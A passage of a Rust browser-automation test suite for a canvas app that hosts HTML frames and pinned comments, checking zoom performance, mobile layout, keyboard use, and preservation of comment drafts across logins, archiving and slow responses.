         const wheel = (more) => surface.dispatchEvent(new WheelEvent('wheel', { clientX: 640, clientY: 480, cancelable: true, ...more }));
         const seen = window.seen = { frames: all().length, worst: 0, most: 0 };
         let last = performance.now();
         setInterval(() => { const now = performance.now(); seen.worst = Math.max(seen.worst, Math.round(now - last)); last = now;
           seen.most = Math.max(seen.most, running().length); }, 10);
         (async () => {
           while (parseInt(document.querySelector('.canvas-tools .zoom').textContent) < 12) { wheel({ deltaY: -90 }); await sleep(16); }
           await sleep(4000);
           const before = running();
           seen.before = before.length;
           for (let n = 0; n < 9; n++) {
             surface.dispatchEvent(new KeyboardEvent('keydown', { key: 'ArrowDown', bubbles: true }));
             await sleep(16);
           }
           // The first of them take as long to load as the machine makes them, and hold the places of those that load at
           // a time: the sixth is waited for, not the clock. Not before the page has had time to let go of what was only
           // passed over, which would count.
           const moved = performance.now();
           while (performance.now() - moved < 500 || running().length <= 5 && performance.now() - moved < 10000) await sleep(20);
           seen.kept = running().filter((box) => before.includes(box)).length;
           seen.after = running().length;
           document.querySelector('.canvas-tools [data-act=all]').click();
           await sleep(1000);
           seen.end = running().length;
         })()",
    );
    browser.wait_for(
        Duration::from_secs(40),
        "the end of it",
        "seen.end !== undefined",
    );
    let seen = browser.see("seen");
    println!("{seen}");
    let number = |name: &str| seen[name].as_i64().unwrap();
    assert_eq!(number("frames"), 200);
    assert!(
        number("before") > 9 && number("after") > 5 && number("most") <= 24,
        "{seen}"
    );
    // What went far away was let go of.
    assert!(
        number("kept") < number("before") && number("end") == 0,
        "{seen}"
    );
    assert!(number("worst") < 1500, "{seen}");
}

#[test]
#[ignore = "needs ChromeDriver"]
fn the_buttons_of_a_frame_in_use_take_the_mouse() {
    let site = Site::new();
    let slug = site.canvas("Screens");
    let first = site.frame(&slug, "First", COUNTS);
    let second = site.frame(&slug, "Second", COUNTS);
    let browser = Browser::of(&site);
    let fills = "document.querySelector('.used[popover]')?.getBoundingClientRect().width === document.documentElement.clientWidth";
    // On the canvas, and on the frame's own page: the mouse goes from what is in the frame to what is above it.
    browser.canvas(&site, &slug);
    browser.running("First");
    browser.wait_inside("First", "window.n");
    browser.click_at(browser.point("First", 0.5, 0.2));
    browser.wait("its use", "box('First').matches('.used')");
    browser.click_at(browser.point("First", 0.5, 0.2));
    browser.wait_inside("First", "b.textContent === '1'");
    browser.click(".used [data-act=fill]");
    browser.wait("the whole window", fills);
    browser.click(".used [data-act=back]");
    browser.wait(
        "the canvas again",
        "!document.querySelector('.used, .frame[popover]') && document.activeElement.dataset.act === 'use'",
    );
    // Chrome learns with its next frames that the mouse is not for the document any more.
    browser.run("setTimeout(() => { window.rested = true; }, 300)");
    browser.wait("a moment", "window.rested");

    // While one is in use, another is moved by its title as ever.
    browser.click_at(browser.point("First", 0.5, 0.2));
    browser.wait("its use", "box('First').matches('.used')");
    let before = site.area(&second);
    let (left, top) = browser.point("Second", 0.05, 0.0);
    browser.drag((left, top - 14), (left + 40, top + 60));
    let start = Instant::now();
    while site.area(&second) == before {
        assert!(start.elapsed() < PATIENCE, "it never moved");
        std::thread::sleep(Duration::from_millis(20));
    }
    assert!(!browser.holds("document.querySelector('.used')"));

    browser.follow(&site.url(&format!("/w/casa/frames/{first}")));
    browser.click(".alone .frame-body");
    browser.wait("its use", "document.querySelector('.alone.used')");
    browser.click(".used [data-act=fill]");
    browser.wait("the whole window", fills);
    browser.press(ESCAPE);
    browser.wait(
        "the page again",
        "!document.querySelector('.used, .frame[popover]')",
    );
}

/// Chrome runs a frame without an origin in a process of its own.
#[test]
#[ignore = "needs ChromeDriver"]
fn a_frame_that_never_ends_leaves_the_page_alive() {
    let site = Site::new();
    let slug = site.canvas("Screens");
    let calm = site.frame(&slug, "Calm", "x");
    let browser = Browser::of(&site);
    browser.canvas(&site, &slug);
    browser.running("Calm");
    // ChromeDriver waits for every frame to answer, so the page has to say by itself how it was: the frame goes as many
    // units to the side as the longest time that the page did nothing, in milliseconds. Then the endless one goes away.
    browser.run(
        "let last = performance.now(), worst = 1, since;
         const step = setInterval(() => {
           const now = performance.now(); if (since) worst = Math.max(worst, now - last); last = now;
           if (!since && box('Endless')?.querySelector('iframe')) since = now;
           if (!since || now - since < 2500) return;
           clearInterval(step);
           const form = new URLSearchParams(new FormData(document.getElementById('canvas:place')));
           for (const [side, value] of Object.entries({ x: Math.round(worst), y: 0, width: 600, height: 400 })) form.set(side, value);
           fetch(box('Calm').querySelector('.frame-title').href + '/place', { method: 'POST', body: form });
           box('Endless').querySelector('iframe').remove();
         }, 10)",
    );
    site.frame(
        &slug,
        "Endless",
        "<script>setTimeout(() => { for (;;); }, 100)</script>",
    );
    let start = Instant::now();
    while site.area(&calm)[0] == 0 {
        assert!(start.elapsed() < PATIENCE, "the page never said how it was");
        std::thread::sleep(Duration::from_millis(50));
    }
    let worst = site.area(&calm)[0];
    assert!(worst < 1000, "{worst} ms");
}

#[test]
#[ignore = "needs ChromeDriver"]
fn the_activity_does_not_ask_again_for_a_frame_that_was_moved() {
    let site = Site::new();
    let slug = site.canvas("Screens");
    let first = site.frame(&slug, "First", "x");
    let browser = Browser::of(&site);
    browser.follow(&site.url("/w/casa/activity"));
    browser.run("window.asked = 0; const { fetch } = window; window.fetch = (...all) => { asked++; return fetch(...all); };
        window.told = 0; const { parse } = JSON; JSON.parse = (text) => { told++; return parse(text); }");
    for x in 1..4 {
        site.agent(
            "PATCH",
            &format!("/frames/{first}"),
            json!({ "x": x * 100 }),
        );
    }
    browser.wait("the events", "told === 3");
    // Longer than it waits before it asks.
    browser.run("setTimeout(() => { window.later = true; }, 300)");
    browser.wait("a moment", "window.later");
    assert_eq!(browser.see("asked"), 0);
    site.agent(
        "PATCH",
        &format!("/frames/{first}"),
        json!({ "title": "Renamed" }),
    );
    browser.wait(
        "what is news",
        "asked && document.querySelector('.activity').textContent.includes('Renamed')",
    );
}

#[test]
#[ignore = "needs ChromeDriver"]
fn a_canvas_and_a_frame_fit_a_phone() {
    let site = Site::new();
    let slug = site.canvas("Screens");
    let first = site.frame(
        &slug,
        "First with a title that is longer than the screen of any phone is wide",
        COUNTS,
    );
    site.frame(&slug, "Second", COUNTS);
    let browser = Browser::of(&site);
    let fits = "document.documentElement.scrollWidth <= innerWidth";
    let bar = "new Set([...document.querySelectorAll('.shell nav a')].map((a) => a.offsetTop)).size === 1";
    for width in [320, 390] {
        browser.width(width);
        for path in [
            "canvas".into(),
            format!("canvases/{slug}"),
            format!("frames/{first}"),
            format!("frames/{first}/versions/1"),
        ] {
            browser.open(&site.url(&format!("/w/casa/{path}")));
            browser.wait("the script", "document.documentElement.dataset.script");
            assert!(browser.holds(fits), "{path} at {width}");
            assert!(browser.holds(bar), "the bar of {path} at {width}");
        }
        browser.canvas(&site, &slug);
        assert!(
            browser.holds("document.documentElement.scrollHeight <= innerHeight"),
            "at {width}"
        );
        assert!(browser.holds("document.querySelector('.canvas-tools').getBoundingClientRect().bottom <= document.querySelector('.shell nav').getBoundingClientRect().top"));
    }
    // Two fingers.
    let zoom = "parseInt(document.querySelector('.canvas-tools .zoom').textContent)";
    let before = browser.see(zoom).as_i64().unwrap();
    let finger = |id: &str, from: i64, to: i64| {
        json!({"type": "pointer", "id": id, "parameters": {"pointerType": "touch"}, "actions": [
            {"type": "pointerMove", "x": from, "y": 400, "duration": 0}, {"type": "pointerDown", "button": 0},
            {"type": "pointerMove", "x": to, "y": 400, "duration": 200}, {"type": "pointerUp", "button": 0},
        ]})
    };
    browser.post(
        "actions",
        &json!({ "actions": [finger("one", 180, 60), finger("two", 210, 330)] }),
    );
    browser.wait("a closer look", &format!("{zoom} > {before} * 2"));
}

#[test]
#[ignore = "needs ChromeDriver"]
fn without_a_script_a_canvas_is_a_list_and_a_frame_is_live() {
    let site = Site::new();
    let slug = site.canvas("Screens");
    let first = site.frame(&slug, "First", "x");
    let browser = Browser::of(&site);
    browser.chrome(
        "Emulation.setScriptExecutionDisabled",
        json!({ "value": true }),
    );
    browser.open(&site.url(&format!("/w/casa/canvases/{slug}")));
    // As ChromeDriver sees it, which needs no script of the page.
    let shown = |css: &str| {
        let element = browser.find(css);
        browser.request(
            "GET",
            format!("{}/element/{element}/displayed", browser.session),
            &json!({}),
        ) == true
    };
    assert!(
        shown(".frame-list .frame-title") && !shown(".surface") && !shown(".frame-list button")
    );
    browser.click(".frame-list .frame-title");
    let address = browser.request("GET", format!("{}/url", browser.session), &json!({}));
    assert_eq!(address, site.url(&format!("/w/casa/frames/{first}")));
    assert!(shown(".frame.alone iframe") && !shown(".frame.alone button"));
}

// ---- Comments on canvases ----

impl Site {
    /// What was said on a frame, the first one first.
    fn said(&self, frame: &str) -> Vec<Value> {
        let list = self.agent("GET", &format!("/frames/{frame}/comments"), json!({}));
        list["items"].as_array().unwrap().clone()
    }

    fn say(&self, frame: &str, body: Value) -> String {
        let said = self.agent("POST", &format!("/frames/{frame}/comments"), body);
        said["id"].as_str().unwrap().to_owned()
    }
}

/// The corner of a pin is its point. `now` is the one that the panel is about.
const TIP: &str = "(() => { const pin = document.querySelector('.frame-marks .pin.now, .frame-marks .mine:not([hidden])');
    const r = pin.getBoundingClientRect(); return [pin.matches('.back') ? r.right : r.left, r.bottom]; })()";
const FIELD: &str = ".talk textarea";
const WRITING: &str =
    "document.activeElement.closest('.talk form') && document.activeElement.name === 'body'";

impl Browser {
    fn at_tip(&self, (x, y): (i64, i64)) {
        let tip = self.see(TIP);
        let away = |axis: usize, to: i64| (tip[axis].as_f64().unwrap() - to as f64).abs();
        assert!(
            away(0, x) <= 2.0 && away(1, y) <= 2.0,
            "{tip}, not {x}, {y}"
        );
    }

    /// Whether the pin is at this point of the frame, seen at once: the view may be on its way.
    fn pinned(&self, title: &str, (x, y): (f64, f64)) {
        let there = format!(
            "(() => {{ const r = box('{title}').querySelector('.frame-marks').getBoundingClientRect(), tip = {TIP};
              return Math.hypot(r.x + r.width * {x} - tip[0], r.y + r.height * {y} - tip[1]) < 2; }})()"
        );
        self.wait("the pin at its point", &there);
    }

    /// Begins to choose a point. A browser aims a click by what it has drawn, and no person clicks before that.
    fn choose_point(&self, button: &str) {
        self.click(button);
        self.drawn();
    }

    fn drawn(&self) {
        self.wait("the mode", "document.body.matches('.aiming')");
        self.run("window.drawn = false; requestAnimationFrame(() => requestAnimationFrame(() => setTimeout(() => { drawn = true }, 50)))");
        self.wait("its picture", "window.drawn");
    }

    /// Sends what is written in the panel, and waits for the comment and its pin.
    fn send(&self) {
        self.click(".talk .comment-form button.primary");
        self.wait("the comment", "document.querySelector('.talk .comment')");
        self.wait("its pin", "document.querySelector('.frame-marks .pin.now')");
    }
}

#[track_caller]
fn assert_point(comment: &Value, x: f64, y: f64) {
    let near = |side: &str, to: f64| (comment[side].as_f64().unwrap() - to).abs() < 0.01;
    assert!(near("x", x) && near("y", y), "not {x}, {y}: {comment}");
}

#[test]
#[ignore = "needs ChromeDriver"]
fn a_comment_goes_where_it_is_clicked_at_any_size() {
    let site = Site::new();
    let slug = site.canvas("Screens");
    let first = site.frame(&slug, "First", COUNTS);
    let second = site.frame(&slug, "Second", COUNTS);
    let browser = Browser::of(&site);
    browser.canvas(&site, &slug);
    browser.running("First");
    browser.running("Second");
    browser.wait_inside("First", "window.n");

    // Closer, and somewhere else.
    for _ in 0..3 {
        browser.click(".canvas-tools [data-act=in]");
    }
    let from = browser.see("(() => { const r = document.querySelector('.surface').getBoundingClientRect(); return [r.x + r.width / 2, r.bottom - 90]; })()");
    let from = (
        from[0].as_f64().unwrap() as i64,
        from[1].as_f64().unwrap() as i64,
    );
    browser.drag(from, (from.0 + 130, from.1 - 40));
    browser.choose_point(".canvas-tools [data-act=comment]");
    browser.wait(
        "the mode",
        "document.querySelector('.talk-hint:popover-open')",
    );
    let at = browser.point("First", 0.8, 0.45);
    browser.click_at(at);
    browser.wait("the form", WRITING);
    browser.at_tip(at);
    // Another place, with what is written.
    browser.type_in(FIELD, "Here, c0+");
    let at = browser.point("First", 0.7, 0.4);
    browser.click_at(at);
    assert_eq!(browser.see("document.activeElement.value"), "Here, c0+");
    browser.send();
    browser.at_tip(at);
    let said = site.said(&first);
    assert_eq!(said[0]["body"], "Here, c0+");
    assert_point(&said[0], 0.7, 0.4);
    // Nothing of it was for the frame, which is as it was.
    assert_eq!(browser.inside("First", "b.textContent"), "0");
    assert!(browser.is_marked());

    // The view moves, and the pin with the frame, and the panel with the pin.
    let panel = "document.querySelector('.talk').getBoundingClientRect().x";
    let before = browser.see(panel).as_f64().unwrap();
    browser.press(ESCAPE);
    browser.press(ESCAPE);
    browser.wait("no mode", "!document.body.matches('.aiming, .shut')");
    browser.click(".frame-marks .pin");
    browser.wait("the thread", "document.querySelector('.talk .comment')");
    browser.click(".canvas-tools [data-act=out]");
    browser.click(".canvas-tools [data-act=out]");
    browser.wait(
        "the panel by its pin",
        &format!("Math.abs({panel} - {before}) > 5"),
    );
    browser.pinned("First", (0.7, 0.4));

    // One that fills the window goes on filling it, and takes no click.
    browser.press(ESCAPE);
    browser.click(".canvas-tools [data-act=all]");
    browser.wait(
        "both",
        "box('Second').querySelector('[data-act=fill]').checkVisibility()",
    );
    browser.run("box('Second').querySelector('[data-act=fill]').click()");
    browser.wait("the window", "document.querySelector('.frame[popover]')");
    browser.choose_point(".frame[popover] [data-act=comment]");
    let at = browser.point("Second", 0.2, 0.75);
    browser.click_at(at);
    browser.wait("the form", WRITING);
    browser.type_in(FIELD, "In the window");
    browser.send();
    assert!(browser.holds("document.querySelector('.frame[popover]')"));
    browser.at_tip(at);
    assert_point(&site.said(&second)[0], 0.2, 0.75);
    assert_eq!(browser.inside("Second", "b.textContent"), "0");
    for _ in 0..3 {
        browser.press(ESCAPE);
    }
    browser.wait("the canvas", "!document.querySelector('.frame[popover]')");

    // On the page of the frame, whose own list has it too.
    browser.follow(&site.url(&format!("/w/casa/frames/{first}")));
    browser.choose_point(".alone [data-act=comment]");
    let at = browser.see("(() => { const r = document.querySelector('.alone .frame-marks').getBoundingClientRect(); return [r.x + r.width * .25, r.y + r.height * .3]; })()");
    let at = (
        at[0].as_f64().unwrap() as i64,
        at[1].as_f64().unwrap() as i64,
    );
    browser.click_at(at);
    browser.wait("the form", WRITING);
    browser.type_in(FIELD, "On its page");
    browser.send();
    browser.at_tip(at);
    assert_point(&site.said(&first)[1], 0.25, 0.3);
    // Another point while one is on its way: it is not said twice.
    browser.click_at((at.0 - 80, at.1 + 40));
    browser.wait("the form", WRITING);
    browser.type_in(FIELD, "Once");
    browser.slow(600);
    browser.click(".talk .comment-form button.primary");
    browser.click_at((at.0 - 160, at.1 + 40));
    browser.wait("the comment", "document.querySelector('.talk .comment')");
    assert!(!browser.holds("document.querySelector('.mine:not([hidden])')"));
    assert_eq!(site.said(&first).len(), 3);
    browser.wait(
        "the list",
        "document.querySelector('#comments').innerText.includes('On its page')",
    );
}

/// What it shows depends on how wide it is laid out, as most pages do: a button at the right, under a text that wraps.
const REFLOWS: &str = "<style>*{margin:0}main{display:flex;flex-wrap:wrap;gap:10px}main>div{flex:1 1 300px;height:120px;background:#eee}
    button{display:block;margin-inline-start:auto;width:90px;height:40px}</style><main><div></div><div></div><div></div></main><button id=b>Pay</button>";

#[test]
#[ignore = "needs ChromeDriver"]
fn a_pin_is_on_the_same_thing_wherever_its_frame_shows() {
    let site = Site::new();
    let slug = site.canvas("Screens");
    let mut frames = Vec::new();
    for (title, width, height) in [("Phone", 390, 844), ("Wide", 1280, 720)] {
        let new = json!({ "title": title, "body": REFLOWS, "width": width, "height": height });
        let frame = site.agent("POST", &format!("/canvases/{slug}/frames"), new);
        frames.push((
            title,
            width,
            height,
            frame["id"].as_str().unwrap().to_owned(),
        ));
    }
    let browser = Browser::of(&site);
    // Where the button is, in fractions of the frame as it is on the canvas.
    let button = "(() => { const r = b.getBoundingClientRect(); return [innerWidth, innerHeight, (r.x + 45) / innerWidth, (r.y + 20) / innerHeight]; })()";
    // The frame, and the pin at the point of the button on it: the layer is over exactly what is drawn.
    let on = "(() => { const shown = document.querySelector('.frame[popover]') ?? document.querySelector('.alone') ?? window.box?.(window.which);
        const [f, m] = ['iframe', '.frame-marks'].map((css) => shown.querySelector(css).getBoundingClientRect());
        const pin = shown.querySelector('.pin');
        if (!pin) return false;
        const p = pin.getBoundingClientRect(), { x, y } = pin.dataset;
        const tip = [pin.matches('.back') ? p.right : p.left, pin.matches('.under') ? p.top : p.bottom];
        return ['x', 'y', 'width', 'height'].every((side) => Math.abs(f[side] - m[side]) < 1)
            && Math.hypot(tip[0] - f.x - f.width * x, tip[1] - f.y - f.height * y) < 2; })()";
    for (title, width, height, id) in &frames {
        browser.canvas(&site, &slug);
        browser.running(title);
        browser.wait_inside(title, "window.b");
        let there = browser.inside(title, button);
        assert_eq!((&there[0], &there[1]), (&json!(width), &json!(height)));
        site.say(
            id,
            json!({"body": "This one", "x": there[2], "y": there[3]}),
        );
        browser.run(&format!("window.which = '{title}'"));
        browser.wait("the pin", on);
        // In all of the window.
        browser.run(&format!(
            "box('{title}').querySelector('[data-act=fill]').click()"
        ));
        browser.wait("the window", "document.querySelector('.frame[popover]')");
        browser.wait("the pin in the window", on);
        assert_eq!(
            browser.inside(title, button),
            there,
            "{title} in the window"
        );
        // The window gets narrow, as when a phone is turned, and wide again: it is drawn for the room that there is now, in
        // the middle, or all of it can be scrolled to.
        for screen in [390, 1280] {
            browser.width(screen);
            let fitted = format!(
                "(() => {{ const body = document.querySelector('.frame[popover] .frame-body'), m = body.querySelector('.frame-marks').getBoundingClientRect();
                  const [w, h] = [innerWidth, innerHeight - body.getBoundingClientRect().top], z = Math.min(2, Math.max(.6, Math.min(w / {width}, h / {height})));
                  const middle = Math.max(0, (w - {width} * z) / 2);
                  return Math.abs(m.width - {width} * z) < 1 && Math.abs(m.x + body.scrollLeft - middle) < 1
                      && body.matches('.larger') === ({width} * z > w + 1 || {height} * z > h + 1); }})()"
            );
            browser.wait(&format!("{title} for a window of {screen}"), &fitted);
            browser.wait("the pin after it", on);
        }
        assert_eq!(browser.inside(title, button), there, "{title} after it");
        // On its page, on a computer and on a phone, and there in all of the window.
        for screen in [1280, 390] {
            browser.width(screen);
            browser.follow(&site.url(&format!("/w/casa/frames/{id}")));
            browser.run("window.box = () => document.querySelector('.alone')");
            browser.wait_inside(title, "window.b");
            browser.wait("the pin on its page", on);
            assert_eq!(browser.inside(title, button), there, "{title} at {screen}");
            browser.run("document.querySelector('.alone [data-act=fill]').click()");
            browser.wait("the window", "document.querySelector('.frame[popover]')");
            browser.wait("the pin in the window", on);
            assert_eq!(
                browser.inside(title, button),
                there,
                "{title} at {screen}, in the window"
            );
            // A comment made there is about the same button, which has to be scrolled to on a phone.
            browser.choose_point(".frame[popover] [data-act=comment]");
            browser.run("document.querySelector('.frame-marks .pin').scrollIntoView({ block: 'center', inline: 'center', behavior: 'instant' })");
            let at = browser.see("(() => { const r = document.querySelector('.frame-marks').getBoundingClientRect(), { x, y } = document.querySelector('.frame-marks .pin').dataset;
                return [r.x + r.width * x, r.y + r.height * y + 6, 6 / r.height]; })()");
            let below = at[2].as_f64().unwrap();
            let at = |axis: usize| at[axis].as_f64().unwrap().round() as i64;
            browser.click_at((at(0), at(1)));
            browser.wait("the form", WRITING);
            browser.type_in(FIELD, "The same");
            browser.send();
            let said = site.said(id);
            // Six pixels under it, where the pin is not.
            let (x, y) = (there[2].as_f64().unwrap(), there[3].as_f64().unwrap());
            assert_point(said.last().unwrap(), x, y + below);
        }
        browser.width(1280);
    }
}

#[test]
#[ignore = "needs ChromeDriver"]
fn the_keyboard_comments_and_reads() {
    let site = Site::new();
    let slug = site.canvas("Screens");
    let frame = site.frame(&slug, "First", COUNTS);
    let browser = Browser::of(&site);
    browser.canvas(&site, &slug);
    browser.running("First");
    browser.press("c");
    browser.wait("the cross", "document.activeElement.matches('.cross')");
    let before = browser.see("document.activeElement.style.left");
    for _ in 0..4 {
        browser.press("\u{E014}");
    }
    assert_ne!(browser.see("document.activeElement.style.left"), before);
    assert!(browser.holds("/from the left/.test(document.getElementById('said').textContent)"));
    browser.press(ENTER);
    browser.wait("the form", WRITING);
    // What is typed is text.
    for key in ["c", "0", "+"] {
        browser.press(key);
    }
    browser.press(TAB);
    browser.press(ENTER);
    browser.wait("the comment", "document.querySelector('.talk .comment')");
    let said = &site.said(&frame)[0];
    assert_eq!(said["body"], "c0+");
    assert!(said["x"].as_f64().unwrap() > 0.51);
    browser.wait("its pin", "document.querySelector('.frame-marks .pin.now')");
    browser.press(ESCAPE);
    browser.wait("the pin has it", "document.activeElement.matches('.pin')");
    browser.press(ESCAPE);
    browser.press(ENTER);
    browser.wait(
        "the comment again",
        "document.querySelector('.talk .comment')",
    );
    assert!(browser.is_marked());
}

#[test]
#[ignore = "needs ChromeDriver"]
fn what_is_written_on_a_canvas_is_never_lost() {
    let site = Site::new();
    let slug = site.canvas("Screens");
    let frame = site.frame(&slug, "First", COUNTS);
    let thread = site.say(&frame, json!({"body": "From an agent", "x": 0.2, "y": 0.2}));
    let browser = Browser::of(&site);
    browser.canvas(&site, &slug);
    browser.running("First");
    browser.wait_inside("First", "window.n");
    let n = browser.inside("First", "n");
    let look = "document.querySelector('.world').getBoundingClientRect().x + document.querySelector('.zoom').textContent";

    // An answer comes while one is being written: it shows, and takes nothing away.
    browser.click(".frame-marks .pin");
    browser.wait("the thread", "document.querySelector('.talk .comment')");
    browser.type_in(FIELD, "Half an ans");
    let view = browser.see(look);
    site.say(&frame, json!({"body": "Another thing", "reply_to": thread}));
    browser.wait(
        "the answer",
        "document.querySelector('.talk').innerText.includes('Another thing')",
    );
    browser.press("w");
    assert_eq!(browser.see("document.activeElement.value"), "Half an answ");
    site.say(&frame, json!({"body": "Elsewhere", "x": 0.9, "y": 0.9}));
    browser.wait(
        "another pin",
        "document.querySelectorAll('.frame-marks .pin').length === 2",
    );
    assert_eq!(browser.see("document.activeElement.value"), "Half an answ");
    assert_eq!((browser.see(look), browser.inside("First", "n")), (view, n));

    // Closed, and open again.
    browser.press(ESCAPE);
    browser.click(".frame-marks .pin");
    browser.wait(
        "the answer",
        &format!("document.querySelector('{FIELD}')?.value === 'Half an answ'"),
    );
    browser.press(ESCAPE);

    // A version comes while a comment is being written: the frame shows it, and the comment is about what was seen.
    browser.press("c");
    browser.drawn();
    browser.click_at(browser.point("First", 0.6, 0.6));
    browser.wait("the form", WRITING);
    browser.type_in(FIELD, "About the first");
    let new = json!({"base_version": 1, "body": "<h1>two</h1>"});
    site.agent("POST", &format!("/frames/{frame}/versions"), new);
    browser.wait(
        "version 2 alone",
        "(() => { const all = box('First').querySelectorAll('iframe'); return all.length === 1 && all[0].src.includes('/versions/2/'); })()",
    );
    browser.wait_inside("First", "document.body.textContent.includes('two')");
    browser.wait(
        "what says so",
        "document.querySelector('.newer').checkVisibility()",
    );
    assert!(browser.holds(WRITING));
    assert_eq!(
        browser.see("document.activeElement.value"),
        "About the first"
    );
    // Away and back: where it was begun is a pin, which has it.
    browser.open(&site.url("/w/casa/board"));
    browser.canvas(&site, &slug);
    browser.click(".frame-marks .mine");
    browser.wait("the form", WRITING);
    assert_eq!(
        browser.see("document.activeElement.value"),
        "About the first"
    );
    browser.send();
    let said = site.said(&frame);
    let last = said.last().unwrap();
    assert_eq!(
        (&last["version"], &last["body"]),
        (&json!(1), &json!("About the first"))
    );
    assert_point(last, 0.6, 0.6);
    assert!(browser.holds("document.querySelector('.pin.now.old')"));
    assert!(!browser.holds("document.querySelector('.mine:not([hidden])')"));

    // Refused: it says why, and the text stays.
    browser.press("c");
    browser.press(ESCAPE);
    browser.choose_point(".canvas-tools [data-act=comment]");
    browser.click_at(browser.point("First", 0.4, 0.7));
    browser.wait("the form", WRITING);
    browser.type_in(FIELD, "Too late");
    // Without telling the page, which would take the frame away.
    let archive = "UPDATE frames SET archived_at = ?1";
    site.w
        .raw_of("casa")
        .execute(archive, [archive_time()])
        .unwrap();
    browser.click(".talk button.primary");
    browser.wait(
        "why",
        "document.querySelector('.talk .error')?.innerText.includes('archived')",
    );
    assert_eq!(browser.see("document.activeElement.value"), "Too late");
    site.w
        .raw_of("casa")
        .execute("UPDATE frames SET archived_at = NULL", [])
        .unwrap();

    let general = &format!(
        "localStorage[Object.keys(localStorage).find((key) => key.endsWith('/frames/{frame}/comments'))]"
    );
    browser.run("const [draft] = Object.keys(localStorage).filter((key) => key.endsWith('/comments/at')); localStorage[draft.replace('/at', '')] = '\\nAbout all'");

    // The session ended: it goes through the login, and is there after it, about the same point.
    browser.chrome("Network.clearBrowserCookies", json!({}));
    browser.click(".talk button.primary");
    browser.wait(
        "the login page",
        "document.querySelector('[name=password]')",
    );
    browser.type_in("[name=username]", "ana");
    browser.type_in("[name=password]", PASSWORD);
    browser.click(".login button.primary, form button.primary");
    browser.wait(
        "the text",
        "document.querySelector('.comment-form textarea')?.value === 'Too late'",
    );
    // Of what was begun about all of the frame, nothing is lost.
    assert_eq!(browser.see(general), "\nAbout all");
    browser.click(".comment-form button.primary");
    browser.wait("the comment", POSTED);
    let said = site.said(&frame);
    assert_eq!(said.last().unwrap()["body"], "Too late");
    assert_point(said.last().unwrap(), 0.4, 0.7);
    assert_eq!(browser.see(general), "\nAbout all");
    let left = "Object.keys(localStorage).filter((key) => key.endsWith('/comments/at')).length";
    assert_eq!(browser.see(left), 0);
}

#[test]
#[ignore = "needs ChromeDriver"]
fn a_comment_at_a_point_outlives_a_login_and_what_comes_after_it() {
    let site = Site::new();
    let slug = site.canvas("Screens");
    let frame = site.frame(&slug, "First", COUNTS);
    let browser = Browser::of(&site);
    browser.canvas(&site, &slug);
    browser.running("First");
    browser.press("c");
    browser.drawn();
    // One half of the way: a number that could be written in two ways.
    browser.click_at(browser.point("First", 0.5, 0.7));
    browser.wait("the form", WRITING);
    browser.type_in(FIELD, "Kept");
    browser.chrome("Network.clearBrowserCookies", json!({}));
    browser.click(".talk button.primary");
    browser.wait(
        "the login page",
        "document.querySelector('[name=password]')",
    );
    browser.type_in("[name=username]", "ana");
    browser.type_in("[name=password]", PASSWORD);
    browser.click(".login button.primary, form button.primary");
    let text = "document.querySelector('.comment-form textarea')?.value === 'Kept' && document.readyState === 'complete'";
    browser.wait("the text", text);
    let place = "document.querySelector('.comment-form').getAttribute('action')";
    let before = browser.see(place);
    browser.mark();
    browser.post("refresh", &json!({}));
    browser.wait(
        "the text after a reload",
        &format!("!window.mark && {text}"),
    );
    assert_eq!(browser.see(place), before);

    // On the canvas it is where it was begun, and nothing of it is left once it is sent.
    browser.canvas(&site, &slug);
    browser.wait(
        "its pin",
        "document.querySelector('.frame-marks .mine:not([hidden])')",
    );
    browser.click(".frame-marks .mine");
    browser.wait("the form", WRITING);
    assert_eq!(browser.see("document.activeElement.value"), "Kept");
    browser.send();
    let said = site.said(&frame);
    assert_eq!((said.len(), &said[0]["body"]), (1, &json!("Kept")));
    assert_point(&said[0], 0.5, 0.7);
    let drafts = "Object.keys(localStorage).filter((key) => key.startsWith('draft:')).length";
    assert_eq!(browser.see(drafts), 0);
    browser.canvas(&site, &slug);
    browser.wait("the frame", "document.querySelector('.frame-marks .pin')");
    assert!(!browser.holds("document.querySelector('.mine:not([hidden])')"));
}

#[test]
#[ignore = "needs ChromeDriver"]
fn a_comment_that_comes_late_takes_no_place() {
    let site = Site::new();
    let slug = site.canvas("Screens");
    let frame = site.frame(&slug, "First", COUNTS);
    let thread = site.say(&frame, json!({"body": "Slow", "x": 0.2, "y": 0.3}));
    let browser = Browser::of(&site);
    browser.canvas(&site, &slug);
    browser.running("First");
    browser.choose_point(".canvas-tools [data-act=comment]");
    browser.wait("the pin", "document.querySelector('.frame-marks .pin')");
    browser.slow(1000);
    let asked = format!(
        "performance.getEntriesByType('resource').filter(({{ name }}) => name.includes('/comments/{thread}')).length"
    );
    // Its answer is there, and what the page does with it is done.
    let answered = |times: i64| {
        browser.wait("the late answer", &format!("{asked} === {times}"));
        browser.run("window.settled = false; setTimeout(() => { settled = true }, 100)");
        browser.wait("what follows it", "window.settled");
    };
    browser.click(".frame-marks .pin");
    browser.click_at(browser.point("First", 0.6, 0.6));
    browser.wait("the form", WRITING);
    browser.type_in(FIELD, "Mine");
    assert_eq!(browser.see(&asked), 0);
    answered(1);
    assert!(browser.holds(WRITING));
    assert_eq!(browser.see("document.activeElement.value"), "Mine");

    // The panel is closed, and then the mode is over: there is nothing to close when Esc comes.
    browser.press(ESCAPE);
    browser.press(ESCAPE);
    browser.wait("no mode", "!document.body.matches('.aiming, .shut')");
    browser.click(".frame-marks .pin");
    browser.press(ESCAPE);
    assert_eq!(browser.see(&asked), 1);
    answered(2);
    assert!(
        browser.holds(
            "!document.querySelector('.talk:popover-open') && !document.body.matches('.shut')"
        )
    );
    // And one that nobody gave up on opens.
    browser.click(".frame-marks .pin");
    browser.wait("the comment", "document.querySelector('.talk .comment')");
}

#[test]
#[ignore = "needs ChromeDriver"]
fn a_link_in_a_comment_is_followed_unless_it_is_to_a_comment_here() {
    let site = Site::new();
    let slug = site.canvas("Screens");
    let frame = site.frame(&slug, "First", COUNTS);
    let other = site.say(&frame, json!({"body": "The other one"}));
    let path = format!("/w/casa/frames/{frame}/comments/{other}");
    // The same path, on another host.
    let elsewhere = Elsewhere::new();
    let body = format!(
        "[here]({path}) and [there](http://{}{path})",
        elsewhere.address
    );
    site.say(&frame, json!({"body": body, "x": 0.3, "y": 0.3}));
    let browser = Browser::of(&site);
    browser.canvas(&site, &slug);
    browser.running("First");
    let open = || {
        browser.click(".frame-marks .pin");
        browser.wait(
            "the links",
            "document.querySelectorAll('.talk .comment .markdown a').length === 2",
        );
    };
    open();
    browser.click(".talk .comment .markdown a:first-of-type");
    browser.wait(
        "the other comment",
